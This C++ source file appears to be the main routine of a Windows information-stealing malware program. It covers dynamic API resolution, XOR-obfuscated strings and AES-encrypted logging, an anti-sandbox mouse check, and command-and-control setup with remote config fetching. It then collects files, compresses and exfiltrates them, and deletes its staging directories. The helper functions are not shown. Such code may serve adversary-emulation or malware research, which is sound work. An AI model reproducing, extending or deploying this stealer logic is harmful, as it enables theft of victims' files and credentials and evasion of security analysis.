/*
 * This file implements the main routine for the infostealer
 */

#include "stealer.hpp"
#include "sandbox.hpp"
#include "cleanup.hpp"

// Perform main infostealer functionality
int wmain() {
    stealer_context stealer_ctx;
    pi_memset(&stealer_ctx, 0, sizeof(stealer_ctx));

    // Resolve required functions
    DWORD result = FetchFunctions(&(stealer_ctx.fp));
    if (result != ERROR_SUCCESS) {
        return result;
    }

    // Start logger
    result = AesLogger::InitializeLogger(&(stealer_ctx.fp), XOR_WIDE_LIT(WIDEN(STEALER_LOG_FILE)), ENCRYPTED_LOGGING, &(stealer_ctx.log_ctx));
    if (result != ERROR_SUCCESS) {
        return result;
    }

    AesLogger::LogInfo(&(stealer_ctx.log_ctx), XOR_LIT("============================="));
    AesLogger::LogInfo(&(stealer_ctx.log_ctx), XOR_LIT("Initialized payload logger."));
    AesLogger::LogInfo(&(stealer_ctx.log_ctx), XOR_LIT("============================="));

    do {
        // Set up remainder of stealer context
        stealer_ctx.h_main_heap = stealer_ctx.fp.fp_HeapCreate(0, MAIN_HEAP_SIZE, MAIN_HEAP_SIZE);
        if (stealer_ctx.h_main_heap == NULL) {
            result = stealer_ctx.fp.fp_GetLastError();
            AesLogger::LogError(&(stealer_ctx.log_ctx), XOR_LIT("Failed to allocate main heap. Error code: %d."), result);  
            break;
        }

        stealer_ctx.p_cfg = reinterpret_cast<stealer_config*>(stealer_ctx.fp.fp_HeapAlloc(stealer_ctx.h_main_heap, HEAP_ZERO_MEMORY, sizeof(stealer_config)));
        if (stealer_ctx.p_cfg == NULL) {
            result = FAIL_HEAP_ALLOCATION;
            AesLogger::LogError(&(stealer_ctx.log_ctx), XOR_LIT("Failed to allocate memory for config."));  
            break;
        }

        stealer_ctx.p_task_ctx = reinterpret_cast<steal_task_context*>(stealer_ctx.fp.fp_HeapAlloc(stealer_ctx.h_main_heap, HEAP_ZERO_MEMORY, sizeof(steal_task_context)));
        if (stealer_ctx.p_task_ctx == NULL) {
            result = FAIL_HEAP_ALLOCATION;
            AesLogger::LogError(&(stealer_ctx.log_ctx), XOR_LIT("Failed to allocate memory for task context."));  
            break;
        }

        stealer_ctx.comms_ctx.log_ctx = &(stealer_ctx.log_ctx);

        stealer_ctx.copy_buf = stealer_ctx.fp.fp_HeapAlloc(stealer_ctx.h_main_heap, HEAP_ZERO_MEMORY, COPY_FILE_BUF_SIZE);
        if (stealer_ctx.copy_buf == NULL) {
            result = ERROR_FAIL_ALLOCATE_COPY_BUF;
            AesLogger::LogError(&(stealer_ctx.log_ctx), XOR_LIT("Failed to allocate memory for copy file buffer."));  
            break;
        }
        stealer_ctx.copy_buf_size = COPY_FILE_BUF_SIZE;

        // Perform anti-sandbox checks before proceeding further
        result = PerformMouseCheck(&(stealer_ctx.fp));
        if (result != ERROR_SUCCESS) {
            AesLogger::LogError(&(stealer_ctx.log_ctx), XOR_LIT("Mouse checks failed with error code %d."), result);
            break;
        }
        AesLogger::LogInfo(&(stealer_ctx.log_ctx), XOR_LIT("Passed mouse check"));
        
        // Establish C2 comms
        result = InitializeComms(&(stealer_ctx.fp), &(stealer_ctx.comms_ctx));
        if (result != ERROR_SUCCESS) {
            AesLogger::LogError(&(stealer_ctx.log_ctx), XOR_LIT("InitializeComms error code %d."), result);
            break;
        }
        AesLogger::LogInfo(&(stealer_ctx.log_ctx), XOR_LIT("Initialized comms."));

        // Fetch config
        result = FetchConfig(&(stealer_ctx.comms_ctx), stealer_ctx.p_cfg);
        if (result != ERROR_SUCCESS) {
            AesLogger::LogError(&(stealer_ctx.log_ctx), XOR_LIT("FetchConfig error code %d."), result);
            break;
        }
        AesLogger::LogInfo(&(stealer_ctx.log_ctx), XOR_LIT("Fetched config."));

        // Log config information
        LogConfig(&(stealer_ctx.log_ctx), stealer_ctx.p_cfg);

        // Get NT path to current directory
        result = GetCurrNtDir(&(stealer_ctx.fp), stealer_ctx.nt_curr_dir, sizeof(stealer_ctx.nt_curr_dir) / sizeof(wchar_t));
        if (result != ERROR_SUCCESS) {
            AesLogger::LogError(&(stealer_ctx.log_ctx), XOR_LIT("GetCurrNtDir error code %d."), result);
            break;
        }

        // Perform searches based on config entries
        PerformCollection(&stealer_ctx);

        // Zip and exfiltrate collected files, delete archives
        CompressAndExfiltrate(&stealer_ctx);

        // Delete staging dir
        RemoveStagingDirectories(stealer_ctx.nt_curr_dir, stealer_ctx.p_cfg, &(stealer_ctx.fp), &(stealer_ctx.log_ctx));
    } while (false);

    AesLogger::LogInfo(&(stealer_ctx.log_ctx), XOR_LIT("Finished. Goodbye."));

    // Tear-down and cleanup
    CommsCleanup(&(stealer_ctx.comms_ctx));

    if (stealer_ctx.p_cfg != NULL) {
        stealer_ctx.fp.fp_HeapFree(stealer_ctx.h_main_heap, 0, stealer_ctx.p_cfg);
        stealer_ctx.p_cfg = NULL;
    }
    if (stealer_ctx.p_task_ctx != NULL) {
        stealer_ctx.fp.fp_HeapFree(stealer_ctx.h_main_heap, 0, stealer_ctx.p_task_ctx);
        stealer_ctx.p_task_ctx = NULL;
    }
    if (stealer_ctx.copy_buf != NULL) {
        stealer_ctx.fp.fp_HeapFree(stealer_ctx.h_main_heap, 0, stealer_ctx.copy_buf);
        stealer_ctx.copy_buf = NULL;
    }
    if (stealer_ctx.h_main_heap != NULL) {
        stealer_ctx.fp.fp_HeapDestroy(stealer_ctx.h_main_heap);
        stealer_ctx.h_main_heap = NULL;
    }
    AesLogger::CloseLogger(&(stealer_ctx.log_ctx));

    return result;
}